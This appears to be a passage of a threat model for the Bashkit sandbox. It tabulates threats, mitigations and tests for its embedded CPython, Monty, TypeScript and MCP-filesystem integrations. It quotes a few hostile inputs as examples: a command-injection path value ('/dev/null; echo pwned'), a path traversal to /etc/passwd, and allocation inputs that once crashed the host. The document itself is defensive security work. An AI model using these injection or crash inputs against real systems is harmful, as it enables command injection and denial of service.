| TM-PY-CPY-003 | Network, process, thread or native-code escape | Critical | No socket or process imports; sockets return `ENOTSUP`; no threads, `ctypes` or dynamic loading in the guest. HTTP only through the `bashkit.http_request` import, which runs `HttpClient` (allowlist, SSRF precheck, hooks, signing, transport, response cap); no network configured means every request is denied | `network_unavailable`, `urllib_cannot_fetch`, `processes_unavailable`, `threads_and_native_code_unavailable`, `denied_and_private_hosts_never_reach_transport`, `redirects_are_rechecked_per_hop`, `no_network_configured` |
| TM-PY-CPY-012 | HTTP bridge abuse: request smuggling or retargeting (CRLF, `Host`, framing headers, odd methods), reading injected credentials, request floods, hanging calls | High | Host validates the request record before dispatch (method set, URL and header caps, token names, no CR/LF/NUL) and drops host-owned headers; credentials are injected on the host after the guest hands over the request; per-call request cap (`max_http_requests`) checked before decoding a borrowed guest record; body copied after validation; timeout capped by the call deadline; errors Display-only, <= 512 bytes | `host_header_cannot_retarget_request`, `header_injection_is_rejected`, `credentials_injected_on_host_only`, `request_cap_per_call`, `call_deadline_bounds_requests`, http.rs unit tests, `cpython_http_fuzz` |
| TM-PY-CPY-004 | CPU exhaustion (busy loops, swallowed exceptions, sleeps) | High | Fuel-driven async yields; every poll checks the call deadline and the request `ExecutionBudget`; sleeps never pass the deadline | `infinite_loop_times_out`, `sleep_is_bounded_by_deadline`, `swallowing_exceptions_cannot_escape_timeout`, `shell_timeout_tighter_than_python_limit_wins`, `cancellation_stops_busy_guest` |
| TM-PY-CPY-005 | Memory exhaustion (guest heap, host-side file buffers) | High | Store limiter caps linear memory (MemoryError in Python); open-file buffers share the same budget; file writes check growth before copying directly from guest memory; guest path copies are capped; VFS limits apply | `huge_allocation_raises_memory_error`, `incremental_growth_raises_memory_error`, `file_buffers_share_the_memory_budget`, `vfs_file_size_limit_applies` |
| TM-PY-CPY-006 | Output and descriptor floods | Medium | `max_output` cap enforced during direct copies from guest memory, with truncation note; 1024 fds per call | `output_is_capped_and_marked_truncated`, `output_flood_loop_is_bounded`, `descriptor_table_is_bounded` |
| TM-PY-CPY-007 | Guest crash (abort, stack overflow, parser bombs) takes down the host | Critical | Traps end only that call (exit 1, Display-only message); instance discarded; shell continues | `deep_c_recursion_is_contained`, `parser_bomb_is_contained`, `abort_is_contained`, `shell_continues_after_guest_failures` |
| TM-PY-CPY-008 | State leaking across calls or tenants | Critical | Fresh instance per call from a copy-on-write snapshot; released slots are reset with `madvise`, never with `pagemap_scan`, which misses written pages on Linux 7.3; per-`Bash` VFS; only exported variables reach `os.environ`; `random` re-seeded per call | `released_slots_keep_no_pages`, `no_state_crosses_calls`, `concurrent_tenants_are_isolated`, `host_environment_not_visible`, `interpreter_state_does_not_persist_between_calls` |
| TM-PY-CPY-009 | Internal shapes leaking through errors (TM-INF-022) | Medium | Trap and host errors formatted via Display, capped at 512 bytes; driver frames stripped from tracebacks | `error_paths_do_not_leak_internals`, `trap_messages_are_display_only`, `cpython_fuzz` |
| TM-PY-CPY-010 | Predictable `hash()` within a call | Low | Accepted: hash flooding is bounded by the call's CPU and memory limits and affects only that call (L-CPY-005) | stance |
| TM-PY-CPY-011 | Code-generation bug in the opt-in native build (`cpython-native`) breaks the wasm sandbox | Medium | Opt-in only; default Pulley runs no generated machine code. Native code is Cranelift output compiled at build time with explicit bounds checks (small reservation), loaded into wasmtime-managed W^X code memory; the same suites (security, fuzz-derived) run on both builds in CI | `cpython_security_tests` under `--features cpython-native` |
| TM-PY-CPY-013 | A vulnerable Wasmtime/Cranelift release lets a crafted guest corrupt or panic the host despite WASI isolation | Critical | Pin a patched runtime line for both snapshot compilation and execution; keep the dependency advisory gate and run the CPython security suite on the pinned build. The pin is the security boundary, not guest correctness | `cargo deny check advisories`; `cpython_security_tests` |

Fuzzing: `cpython_security_tests` runs bounded proptest cases (arbitrary
source, stitched os/sys/file fragments, arbitrary CLI arguments) through
`assert_no_leak`; `fuzz/fuzz_targets/cpython_fuzz.rs` runs nightly under
cargo-fuzz with the host-environment canary.

## Python / Monty Security (TM-PY)

> **Experimental.** Monty is an early-stage Python interpreter that may have
> undiscovered crash or security bugs. Resource limits are enforced by Monty's
> runtime. This integration should be treated as experimental.

Bashkit embeds the Monty Python interpreter (pydantic/monty) with VFS bridging.
Python `pathlib.Path` and `open()` operations are bridged to Bashkit's virtual
filesystem via Monty's OsCall pause/resume mechanism. This section covers
threats specific to the Python builtin.

### Architecture

```
Python code → Monty VM → OsCall pause → Bashkit VFS bridge → resume
```

Monty never touches the real filesystem. All `Path.*` and `open()` operations
yield `OsCall` events that Bashkit intercepts and dispatches to the VFS.

### Threats

| ID | Threat | Severity | Mitigation | Test |
|----|--------|----------|------------|------|
| TM-PY-001 | Infinite loop via `while True` | High | Monty time limit (30s; Python bindings: `timeout_seconds`, see TM-PY-039) | `threat_python_infinite_loop` |
| TM-PY-002 | Memory exhaustion via large allocation | High | Monty max_memory (64MB) read from bashkit's per-VM allocator meter (TM-PY-032), which also caps collected `print` output | `threat_python_memory_exhaustion` |
| TM-PY-003 | Stack overflow via deep recursion | High | Monty max_recursion (200) + parser depth limit (200, since 0.0.4) | `threat_python_recursion_bomb` |
| TM-PY-004 | Shell escape via os.system/subprocess | Critical | Monty has no os.system/subprocess implementation | `threat_python_no_os_operations` |
| TM-PY-005 | Real filesystem access via open() | Critical | VFS bridge opens only Bashkit VFS files, not host files | `threat_python_no_filesystem` |
| TM-PY-006 | Error info leakage via stdout | Medium | Errors go to stderr, not stdout | `threat_python_error_isolation` |
| TM-PY-007 | Silent failure masks malicious script errors | Low | Syntax errors return non-zero exit code | `threat_python_syntax_error_exit` |
| TM-PY-008 | Exit-code spoofing across the python/bash boundary | Low | `sys.exit(N)` propagates N to bash `$?` | `threat_python_exit_code_propagation` |
| TM-PY-009 | Degenerate input (`-c ''`) crashes the builtin | Low | Empty code fails gracefully with an error | `threat_python_empty_code` |
| TM-PY-010 | Error text leaks into pipeline data | Medium | Pipeline consumers receive stdout only; tracebacks stay on stderr | `threat_python_pipeline_error_handling` |
| TM-PY-011 | Command substitution captures stderr diagnostics | Medium | `$(python ...)` captures stdout only | `threat_python_subst_captures_stdout` |
| TM-PY-012 | Shell escape via Python `eval`/`exec` | Critical | Monty has no `os.system`/`subprocess`; `exec`/`eval` (Monty 1.x) run inside the same VM, limits and OS-call bridge | `threat_python_no_shell_exec` |
| TM-PY-032 | Cross-tenant memory accounting / process abort | Critical | Upstream Monty 1.x reads a process-wide allocator counter and `monty-alloc` aborts the process. Forked `monty_types::set_memory_probe` reads a per-VM `VmMeter` fed by `bashkit::MeteredAllocator` (thread-local, exact sync VM windows); allocator never aborts; `python3` fails closed when the allocator is not installed | `python_tenant_isolation_tests::*`, `python_tenant_stress_tests::*`, `fuzz/fuzz_targets/python_fuzz.rs` (nightly, metered allocator, 32 MiB cap under libFuzzer RSS limit) |
| TM-PY-033 | ReDoS via `re` | High | `re` enabled since 2026-11-05: plain patterns run on the linear-time `regex` engine, backreference/lookaround patterns on `fancy-regex` with a backtrack cap (`re.PatternError`), match loops stopped by the time limit | `python_security_tests::regex_redos_patterns_are_bounded`, `regex_loop_is_stopped_by_time_limit`, `regex_huge_pattern_is_rejected_or_bounded` |
| TM-PY-034 | Uninterruptible VM loop ignores cancellation / shared budget | High | Forked `monty_types::set_checkpoint_hook` runs the request `ExecutionBudget` check at every VM time checkpoint; `Err` stops the run uncatchably | `python_security_tests::whitebox_resource_limits::*`, budget tests in `builtins::python`, `python_tenant_stress_tests::*` (spin, abandoned calls, budget reuse) |
| TM-PY-035 | Shared object graph expands exponentially in host conversion | High | Monty 1.x `MontyObject` graphs can share children; every host converter (runtime values, scripted-tool JSON, Python binding) walks with a node cap (100k / 1M) | `runtime_value` and `tool_registry` unit tests |
| TM-PY-036 | Host-call loop outruns the time limit / starves the worker thread | High | Monty 1.x pauses its clock while suspended on the host, so `max_duration` counted VM time only. The host-call loop checks the wall-clock deadline at every OS/external call and yields to the executor there | `python_tenant_stress_tests::host_call_loops_stop_at_the_wall_clock_limit`, `python_tenant_stress_tests::abandoned_calls_do_not_poison_the_worker_threads` |
| TM-PY-037 | Shared-graph walk outlives the time limit | Critical | Upstream amortized checks key on the per-loop index, so recursive `repr`/compare over `x = [x, x]` never checks time and blocks the thread past every limit. Fork counts all `*_every` calls on one tracker-wide tick, and every recursion step counts too, so walks that upstream does not check at all (`==` and `hash` of dataclasses, tuples in 1.7) stop as well. `repr` errors on a time or memory hit and never truncates: a shared graph over the memory limit used to go on with `...` without reading the clock | `python_security_tests::whitebox_resource_limits::shared_graph_walks_respect_time_limit`, `shared_graph_repr_over_the_memory_limit_stops`, `class_hierarchies_respect_time_limit` |
| TM-PY-038 | `json.dumps` indent/separators bypass memory preflight | Critical | Upstream built `' ' * indent` and wrote `indent`/`separators` strings per item and per depth level without a size check; `MeteredAllocator` cannot refuse, so `json.dumps([1], indent=10**12)` aborted the whole process. Fork preflights the indent repeat (`check_repeat_size`) and every separator/indent write through the output-growth check, raising `MemoryError` | `python_tenant_isolation_tests::json_dumps_*` | **MITIGATED** |
| TM-PY-039 | CPU-bound Python run holds a shared worker thread for its whole time limit | Medium | A VM loop with no host calls (`while True: pass`) runs inline on the async worker and yields only at host calls (TM-PY-036), so co-tenants on that thread wait until `max_duration` or the execution deadline stops it. The profile caps each `python3` run (30 s, Hardened 10 s). Python `Bash`/`BashTool(timeout_seconds=...)`, Node `timeoutMs`, C `limits.timeout_ms` and CLI `--timeout` set that cap too, so a host that raises them accepts a longer worst-case hold; multi-tenant hosts keep `timeout_seconds` short or give each tenant its own runtime/thread. TypeScript is covered separately by TM-TS-028 | `test_tool_runtimes.py::test_timeout_seconds_raises_runtime_time_limit` |
| TM-PY-040 | VFS module imports widen the attack surface | High | Opt-in `PythonLimits::vfs_imports` (off by default; Python `python_imports=`, Node `pythonImports`). Reads only through the VFS with the same bounded, budget-charged read as `Path.read_text` (no access `open()` lacks); bundled modules resolve first, so `json.py` etc. cannot shadow them; only identifier names reach the host (no `__import__`/`importlib`; `ImportArgs::candidates` re-validates); `__path__` capped at 32 absolute dirs; per-run caps on modules (256), module size (1 MiB, refused by the read charge before materializing) and searches incl. misses (1024); import-time code runs under the same VM memory/time/recursion limits; no module cache outlives a run or crosses tenants. Residual: a file planted in a searched directory runs on import (CPython's cwd/script-dir hijack), which is why it stays opt-in | `python_vfs_import_tests::*` (incl. `backends::host_mounts::*`, `properties::*`), `test_python_imports.py`, `integration.spec.ts` (pythonImports), `fuzz/fuzz_targets/python_import_fuzz.rs` |
| TM-PY-041 | Write at an offset past the end makes a huge file, or many small writes read it again and again | High | Monty 1.7 sends binary writes with an offset (`WriteBytesAt`), and `f.seek(10**12); f.write(b'x')` asks for a gap of zeros. A write past the end is refused with `NotImplementedError`. A write at the known end is an append. Any other write reads the file with the same bounded, budget-charged read as `Path.read_bytes` and writes it back under the VFS file limits | `python_integration_tests::monty_1_7::*` |
| TM-PY-013 | Unknown CLI options smuggle behavior | Low | Unknown `python` options rejected with exit 2 | `threat_python_unknown_options` |
| TM-PY-014 | Python escapes Bashkit resource limits | High | Bashkit `ExecutionLimits` apply to the `python` command like any builtin | `threat_python_respects_bash_limits` |
| TM-PY-015 | Real filesystem read via pathlib | Critical | VFS bridge reads only from Bashkit VFS, not host | `threat_python_vfs_no_real_fs` |
| TM-PY-016 | Real filesystem write via pathlib | Critical | VFS bridge writes only to Bashkit VFS | `threat_python_vfs_write_sandboxed` |
| TM-PY-017 | Path traversal (../../etc/passwd) | High | VFS resolves paths within sandbox boundaries | `threat_python_vfs_path_traversal` |
| TM-PY-018 | Bash/Python VFS isolation breach | Medium | Shared VFS by design; no cross-tenant access | `threat_python_vfs_bash_python_isolation` |
| TM-PY-019 | Crash on missing file | Medium | FileNotFoundError raised, not panic | `threat_python_vfs_error_handling` |
| TM-PY-020 | Network access from Python | Critical | Monty has no socket/network module | `threat_python_vfs_no_network` |
| TM-PY-021 | VFS mkdir escape | Medium | mkdir operates only in VFS | `threat_python_vfs_mkdir_sandboxed` |
| TM-PY-022 | Parser/VM crash kills host | Critical | Parser depth limit (since 0.0.4) prevents parser crashes; Monty runs in-process with resource limits |, (removed: subprocess tests no longer applicable) |
| TM-PY-023 | Shell injection in Python wrapper | High | Every shell command in `bashkit-python/bashkit/deepagents.py` (read/write/ls/find/grep/etc.) wraps user-supplied paths in `shlex.quote(...)` before f-string interpolation | **MITIGATED** |
| TM-PY-024 | Heredoc content injection | High | `deepagents.py` write() builds a per-call random delimiter (`BASHKIT_EOF_<hex>` via `secrets.token_hex(8)`), so content containing the literal `BASHKIT_EOF` cannot terminate the heredoc | **MITIGATED** |
| TM-PY-025 | GIL deadlock in execute_sync | High | `execute_sync()` calls `rt.block_on()` without releasing GIL; tool callbacks reacquire GIL | **MITIGATED** |

**TM-PY-023 / TM-PY-024** (mitigated): `crates/bashkit-python/bashkit/deepagents.py` built shell
commands via f-string interpolation, so a path like `/dev/null; echo pwned > /file` injected
commands, and heredoc content containing `BASHKIT_EOF` terminated `write()`'s heredoc early.
Fixed per the table rows (`shlex.quote` everywhere; per-call random heredoc delimiter).

**TM-PY-025** (mitigated): every blocking-on-tokio entry point in
`crates/bashkit-python/src/lib.rs` (`execute_sync`, `reset`, `snapshot`, and `BashTool`
equivalents) wraps `rt.block_on(...)` in `Python::allow_threads(...)`, so tool callbacks
re-entering Python no longer race the caller's GIL hold.

| TM-PY-026 | reset() discards security config | `BashTool.reset()` creates new `Bash` with bare builder, dropping all configured limits | `PyBash::reset` and `BashTool::reset` rebuild via `replace_live_bash_with_builder` + `build_live_builder`, which preserves the original limits, env, and registered builtins | **MITIGATED** |
| TM-PY-027 | Unbounded recursion in JSON conversion | `py_to_json`/`json_to_py` recurse without depth limit on nested dicts/lists | `json_to_py_inner`, `py_to_json_inner`, and the MontyObject converters all carry a `depth` arg; depth > `MAX_NESTING_DEPTH = 64` raises `ValueError("… nesting depth exceeds maximum of 64")` | **MITIGATED** |
| TM-PY-030 | GIL deadlock / exit crash via async-callback private loop | Private-loop dispatch blocked on a rendezvous channel while attached (GIL held); pyclass dealloc joined in-flight blocking tasks that must re-attach to finish (froze the whole process, observed as a 6 h CI hang); worker thread attached during interpreter finalization to close its loop (SIGABRT at process exit); a timed-out callback's blocking-pool dispatch thread stayed parked in its result receive and re-attached after the exit hook returned, racing `Py_FinalizeEx` (flaky SIGABRT, "FATAL: exception not rethrown") | Deterministic teardown protocol: dispatch detaches around send/receive; in-flight callbacks are cancelled and workers/runtime joined with the GIL released while the interpreter is alive; every native task that may attach enrolls in the atexit barrier, abandoned blocking dispatch included, so finalization cannot begin while a re-attach is owed; once the atexit-set exit flag flips, threads skip Python and the OS reclaims resources | **MITIGATED** |

**TM-PY-026** (mitigated): see table. Regression tests:
`tests/test_python_security.py::test_bash_reset_preserves_limits`,
`…test_bashtool_reset_preserves_limits`.

**TM-PY-027** (mitigated): see table. Coverage:
`tests/_security_advanced.py::JsonConversionBoundariesTests`.

Python-package external handlers now share the lease-bound callback sessions
used by custom builtins. Pending private-loop tasks have per-work-item
cancellation: a timeout cancels that callback instead of leaving host I/O running
until tool teardown, without cancelling the next request on the shared loop.
Reentry detection follows the handler's ContextVar (including child tasks), so
concurrent unrelated requests can queue without gaining recursive live-VFS
access. Evidence: `test_external_functions.py` timeout/reuse, queued requests,
caller-loop/context, cancellation and retained-FS-handle regressions, shared
across embedded Python and TypeScript. TypeScript value conversion is bounded
at 64 levels and rejects functions and non-JSON host values before execution
continues (`test_typescript_external_functions.py`).

Native async result deliveries enroll before entering Python. The atexit hook
first closes private-loop creation, cancels callbacks and joins private workers
while Python is still attachable, including callbacks unwinding after timeout.
It then closes enrollment and drains already-enrolled deliveries with the GIL released;
new deliveries skip Python. This prevents a worker's post-publication reference
cleanup racing CPython finalization, which can otherwise segfault after a fully
awaited execution. `test_teardown_determinism.py::test_exit_waits_for_native_result_delivery_to_return`
forces this window for Bash, BashTool and ScriptedTool (TM-PY-030).
`test_exit_drains_private_callback_cancellation` forces cancellation cleanup to
overlap process exit for custom builtins and both embedded runtimes.

**TM-PY-030** (mitigated): four crash/deadlock variants in the async-callback
private-loop machinery (`crates/bashkit-python/src/lib.rs`), resolved by a
deterministic teardown protocol and root-cause channel fix. (1) `PyPrivateAsyncLoop::run_awaitable`
originally sent work to the dedicated worker thread over a `sync_channel(0)` rendezvous
while attached; on first use the worker must attach (acquire the GIL) to create its
asyncio loop before it can `recv()`, so dispatcher and worker waited on each other.
**Root-cause fix**: the work-dispatch channel is now an unbounded `channel()`, so
`send()` is non-blocking and the GIL need not be released around it, only the
result `recv()` runs inside `py.detach(...)`. Queue depth is ≤ 1 in practice because
the caller blocks on `result_rx.recv()` before issuing another send. Regression test:
`test_async_callbacks.py::test_async_callback_execute_sync_first_private_loop_call_does_not_deadlock`. (2) Pyclass dealloc runs attached and dropped the
last `Arc<Runtime>`; tokio's default `Runtime::drop` joins in-flight blocking tasks,
and an abandoned (timed-out) callback task must re-attach to finish, freezing the
entire interpreter. (3) The private-loop worker attached on its exit path while the
interpreter was finalizing, `Py_Finalize` gc is what usually wakes it, which fatals
CPython (`PyGILState_Release`, SIGABRT; `Python::try_attach` cannot detect
finalization before 3.13). (4) `execute_sync` dispatches a private-loop
callback from Tokio's blocking pool, and a timeout abandons that task: dropping a
`JoinHandle` cannot cancel a *blocking* task, so the pool thread stayed parked in
`result_rx.recv()` with the GIL released. The exit hook joined the private-loop
worker, which hands the cancelled result to that thread at the very end of the
hook, leaving its re-attach to race `Py_FinalizeEx`. The task was never enrolled
in the delivery barrier, so nothing waited for it. Losing that race aborts the
process on CPython < 3.13: `take_gil` sees the thread must exit and calls
`PyThread_exit_thread()`, whose `pthread_exit` forced unwind crosses Rust frames
that never rethrow it, so glibc kills the process with
"FATAL: exception not rethrown" (SIGABRT). Observed as a rare flake in
`test_interpreter_exit_does_not_crash[abandoned]`. **Fix**: the dispatch enrolls
via `async_bridge::enroll_python_work()` and holds the guard across its Python
work and its own `Py`/session drops, so the barrier drains it before
finalization; past the boundary it skips Python entirely.

Teardown protocol: an `atexit` handler registered at module import sets
`INTERPRETER_AT_EXIT`; atexit runs at the very start of `Py_FinalizeEx`, strictly
before the phase in which native threads may no longer attach, so the flag cleanly
splits two regimes. While the interpreter is alive, teardown is fully deterministic:
pyclass `Drop` cancels in-flight callbacks (each callback runs as a published
`asyncio.Task`; cancellation goes through `call_soon_threadsafe(task.cancel)`, and a
`closing` flag rejects queued-but-unstarted items), `PyPrivateAsyncLoop::shutdown`
joins the worker, which closes its loop before exiting, freeing its fds, and
`PyRuntime::drop` joins the tokio blocking pool; every join runs via
`join_without_gil` (detach first when `PyGILState_Check` says the dropping thread is
attached), eliminating the GIL deadlock. Once the flag is set, threads skip Python
entirely and the OS reclaims resources at process exit, the only regime in which
deterministic cleanup is impossible by CPython's own rules. Regression tests:
`tests/test_teardown_determinism.py` (exact thread-count and fd-count determinism,
bounded cancellation, interpreter-exit subprocess stress) plus
`tests/test_async_callbacks.py::test_async_callback_execute_sync_honors_timeout` and
`…::test_dealloc_during_inflight_callback_does_not_deadlock`; variant (3) is also
covered by the `langgraph_async_tool.py` example run in the Python CI Examples job.

| ~~TM-PY-029~~ | ~~Host clock information disclosure~~ | ~~`datetime` exposes host time and timezone~~ | Fixed virtual clock (**FIXED**) |

**TM-PY-029** (fixed): Python time reads use a fixed virtual instant
(2024-01-01T00:00:00Z, `VIRTUAL_NOW_UNIX_SECS` in `builtins/python.rs`, the
same one `date` uses). Since Monty 1.4 the run's `OsPolicy` also pins
`DateTimeSource::Fixed` and `SleepMode::Zero`, so Monty's defaults (host clock,
real sleep) never apply.

### VFS Bridge Security Properties

1. **No real filesystem access**: All Path and open operations go through Bashkit's VFS.
   `/etc/passwd` in Python reads from VFS, not the host.
2. **Shared VFS with bash**: Files written by `echo > file` are readable by
   Python's `open(file).read()` / `Path(file).read_text()`, and vice versa.
   This is intentional.
3. **Path resolution**: Relative paths are resolved against the shell's cwd.
   Path traversal (`../..`) is constrained by VFS path normalization.
4. **Error mapping**: VFS errors are mapped to standard Python exceptions
   (FileNotFoundError, IsADirectoryError, etc.), not raw panics.
5. **Resource isolation**: Monty's own limits (time, memory, allocations,
   recursion) are enforced independently of Bashkit's shell limits.

### Direct Integration

Monty runs directly in the host process. Resource limits (memory, allocations,
time, recursion) are enforced by Monty's own runtime, not by process isolation.
All VFS operations are bridged in-process, Python code never touches the real
filesystem.

### Supported OsCall Operations

All bridged to VFS methods: `Path.exists/is_file/is_dir/is_symlink/stat` → `fs.stat()`/`fs.exists()`;
`open()`, `Path.open/read_text/read_bytes/write_text/write_bytes` and append-mode writes →
`fs.read_file()`/`fs.write_file()`; `Path.mkdir` → `fs.mkdir()`; `Path.unlink/rmdir` →
`fs.remove()`; `Path.iterdir` → `fs.read_dir()`; `Path.rename` → `fs.rename()`;
`Path.resolve/absolute` → identity (no symlink resolution); `os.getenv`/`os.environ` →
`ctx.env` (never host env).

---

## TypeScript / ZapCode Security (TM-TS)

> **Experimental.** ZapCode is an early-stage TypeScript interpreter that may
> have undiscovered crash or security bugs. Resource limits are enforced by
> ZapCode's VM. This integration should be treated as experimental.
>
> **Opt-in only.** TypeScript builtins (ts, node, deno, bun) are NOT registered
> by default. They require both the `typescript` Cargo feature flag AND an
> explicit `.typescript()` call on the builder. Without both, these commands
> are unavailable.

Bashkit embeds the ZapCode TypeScript interpreter (zapcode-core) with VFS
bridging via external function suspend/resume. TypeScript code can access the
virtual filesystem through registered external functions. This section covers
threats specific to the TypeScript builtin.

### Architecture

```
TypeScript code → ZapCode VM → ExternalFn suspend → Bashkit VFS bridge → resume
```

ZapCode never touches the real filesystem. External function calls suspend the
VM, Bashkit intercepts and dispatches to the VFS, then resumes execution.

### Opt-in Design

TypeScript execution requires two explicit opt-in steps, matching the Python builtin pattern:
(1) Cargo feature `typescript` (compiles zapcode-core) and (2) builder registration
`.typescript()` (registers ts/node/deno/bun). Without both, the commands are unavailable.

### Threats

| ID | Threat | Severity | Mitigation | Test |
|----|--------|----------|------------|------|
| TM-TS-001 | Infinite loop via `while (true) {}` | High | ZapCode time limit (default 30s) | `threat_ts_infinite_loop` |
| TM-TS-002 | Memory exhaustion via large allocation | High | Bashkit-enforced max_memory (64MB, TM-TS-026) + ZapCode max_allocations (1M) | `threat_ts_memory_exhaustion` |
| TM-TS-003 | Stack overflow via deep recursion | High | ZapCode max_stack_depth (512) | `threat_ts_stack_overflow` |
| TM-TS-004 | Allocation bomb (many small objects) | High | ZapCode max_allocations (1M) | `threat_ts_allocation_bomb` |
| TM-TS-005 | Real filesystem access via VFS | Critical | VFS bridge reads only from Bashkit VFS, not host | `threat_ts_vfs_no_real_fs` |
| TM-TS-006 | VFS write escapes to host | Critical | VFS bridge writes only to Bashkit VFS | `threat_ts_vfs_write_sandboxed` |
| TM-TS-007 | Path traversal (../../etc/passwd) | High | VFS resolves paths within sandbox boundaries | `threat_ts_vfs_path_traversal` |
| TM-TS-008 | Bash/TypeScript VFS data corruption | Medium | Shared VFS by design; no cross-tenant access | `threat_ts_vfs_bash_ts_shared` |
| TM-TS-009 | Crash on missing file | Medium | Error string returned, not panic | `threat_ts_vfs_error_handling` |
| TM-TS-010 | VFS mkdir escape | Medium | mkdir operates only in VFS | `threat_ts_vfs_mkdir_sandboxed` |
| TM-TS-011 | VFS operations escape to host /tmp | Critical | All operations go through Bashkit VFS | `threat_ts_vfs_no_host_escape` |
| TM-TS-012 | Error info leakage via stdout | Medium | Errors go to stderr, not stdout | `threat_ts_error_isolation` |
| TM-TS-013 | Syntax error crashes host | Medium | Non-zero exit code, error on stderr | `threat_ts_syntax_error_exit` |
| TM-TS-014 | Exit code not propagated | Low | Exit code flows to bash $? | `threat_ts_exit_code_propagation` |
| TM-TS-015 | Empty code crashes | Low | Non-zero exit, error message | `threat_ts_empty_code` |
| TM-TS-016 | Pipeline error leakage | Medium | Errors on stderr, not passed to pipe | `threat_ts_pipeline_error_handling` |
| TM-TS-017 | Unknown options accepted | Low | Unknown flags return non-zero | `threat_ts_unknown_options` |
| TM-TS-018 | TypeScript bypasses Bashkit limits | Medium | Command budget still enforced | `threat_ts_respects_bash_limits` |
| TM-TS-019 | Command subst captures errors | Medium | Only stdout captured by $() | `threat_ts_subst_captures_stdout` |
| TM-TS-020 | Bash var expansion injection | Medium | By-design; use single quotes to prevent | `threat_ts_variable_expansion` |
| TM-TS-021 | Shell command execution from TS | Critical | No process/subprocess/exec globals | `threat_ts_no_shell_exec` |
| TM-TS-022 | Script reads from host filesystem | Critical | Script file loaded via VFS | `threat_ts_script_from_vfs` |
| TM-TS-023 | Shebang line injection | Low | Shebang stripped safely | `threat_ts_shebang_stripped` |
| TM-TS-024 | Deeply nested source overflows the native stack in ZapCode's parser/compiler and aborts the host process | Critical | Conservative nesting estimate rejects depth > 1000 before ZapCode; parse/compile run on a 128 MiB-stack thread (4x debug margin) | `deeply_nested_source_fails_cleanly`, `deep_nesting_at_the_limit_does_not_overflow`, `deep_nesting_past_the_limit_is_rejected` |
| TM-TS-025 | `'a'.padStart(2**40)` / `padEnd` asks the allocator for ~1 TiB and aborts the host process (all tenants) | High | Vendored ZapCode `bashkit fork:` edit caps the target length at 10,000,000 (same cap as `repeat`) and fails the run with `AllocationLimitExceeded` | `threat_ts_pad_huge_length_fails_cleanly` |
| TM-TS-026 | Script grows memory past `max_memory` (doubling strings/arrays, or joining/stringifying/printing an array that shares one big string many times) and the failed allocation aborts the host process (all tenants) | Critical | ZapCode 1.5.1 never read `memory_limit_bytes`. Each run gets a per-VM `vm_meter` (charged by `MeteredAllocator`); every instruction stops the run once live heap passes `max_memory`, and amplifying operations (`join`, array `toString`, `JSON.stringify`, `concat`, `console.log`, `repeat`, `split`, `replace`, `padStart`) size their output first and refuse. ts fails closed when `MeteredAllocator` is not the global allocator | `threat_ts_memory_doubling_fails_cleanly`, `threat_ts_shared_string_amplification_fails_cleanly`, `threat_ts_memory_limit_is_per_run`, `ts_tenant_stress_tests::*`, `fuzz/fuzz_targets/ts_fuzz.rs` (nightly, metered allocator, 32 MiB cap under libFuzzer RSS limit) |
| TM-TS-027 | Host-call loop outruns the time limit / starves the worker thread | High | ZapCode restarts its clock at every resume, so `max_duration` bounded one VM step and `while (true) { await writeFile(...) }` ran until the shell timeout (30 s under a 500 ms limit). The host-call loop checks the wall-clock deadline at every call, caps each host callback at the remaining time, and yields to the executor there | `ts_tenant_stress_tests::ts_host_call_loops_stop_at_the_wall_clock_limit`, `ts_tenant_stress_tests::ts_abandoned_calls_do_not_poison_the_worker_threads` |
| TM-TS-028 | CPU-only VM steps starve Tokio workers and create unbounded 128 MiB-stack threads | High | Native VM execution and the dedicated-thread join run on Tokio's blocking pool, never an async worker. A process-wide semaphore caps active VM threads (default: available parallelism, at most 4; host-configurable before first use); admission wait and blocking completion share the run deadline. A timed-out blocking step may finish in the background, but retains its permit, so abandoned work and stack reservations remain bounded | `ts_tenant_stress_tests::ts_cpu_loop_does_not_starve_current_thread_timer`, `ts_cpu_loops_do_not_starve_all_multi_thread_workers`, `builtins::typescript::tests::vm_admission_caps_active_threads_and_times_out_queued_steps` |
| TM-TS-029 | Converting TypeScript callback arguments can exhaust host memory outside the VM meter | High | Shared dispatch checks aggregate value count, string and key bytes per occurrence, and nesting before invoking a registered callback. It passes the checked arguments by ownership | `external_call_enforces_aggregate_argument_limits` |

### Blocked Language Features

ZapCode blocks these at the language level (not just runtime):

| Feature | Status | Rationale |
|---------|--------|-----------|
| `eval()` | Blocked | Dynamic code execution escape |
| `Function()` constructor | Blocked | Dynamic code generation |
| `import` / `require` | Blocked | Module system not implemented |
| `process` global | Blocked | No Node.js process API |
| `Deno` global | Blocked | No Deno runtime API |
| `Bun` global | Blocked | No Bun runtime API |
| `globalThis.process` | Blocked | No runtime globals |
| `__proto__` mutation | Blocked | Prototype pollution prevention |

### VFS Bridge Security Properties

Same five properties as the Python VFS bridge (see TM-PY section): no real filesystem access,
intentionally shared VFS with bash, cwd-relative path resolution constrained by VFS
normalization, errors returned as strings (not panics), and ZapCode's own resource limits
(time, memory, stack, allocations) enforced independently of Bashkit's shell limits.

### Supported VFS Operations

External functions, all VFS-bridged: `readFile(path) → string`, `writeFile(path, content)`,
`exists(path) → boolean`, `readDir(path) → string[]`, `mkdir(path)`, `remove(path)`,
`stat(path) → JSON string`.

### Known Limitation

`ZapcodeSnapshot::resume()` does not expose the VM's accumulated stdout.
This means `console.log()` output produced *after* a VFS call (external
function) is not captured. Use the return-value pattern instead, the last
expression's value is printed. This is a `zapcode-core` API limitation.

---

## MCP Filesystem Security (TM-MCP)

> **Opt-in.** Feature `mcpfs` (off by default) mounts MCP servers as a
> read-only tree with the [openai/mcpfs](https://github.com/openai/mcpfs)
> interface. Servers are untrusted: their names, schemas, descriptions,
> resource bytes and tool results are attacker-controlled data. See
> [MCP Filesystem](../integrations/mcp-filesystem.md).

Servers are reached either through the instance's `HttpClient` (Streamable
HTTP) or through a host-supplied `McpClient`. The sandbox never spawns a server
process and never dereferences resource URIs itself.

### Threats

| ID | Threat | Severity | Mitigation | Test |
|----|--------|----------|------------|------|
| TM-MCP-001 | Hostile catalog names escape the mount or break paths | High | mcpfs name encoding is total: no `/`, NUL, `.`/`..` components, `~` reserved, overlong components hashed; collisions get distinct names | `mcpfs::tree::tests::paths_are_unique_and_confined`, `prefix_collisions_keep_both_files` |
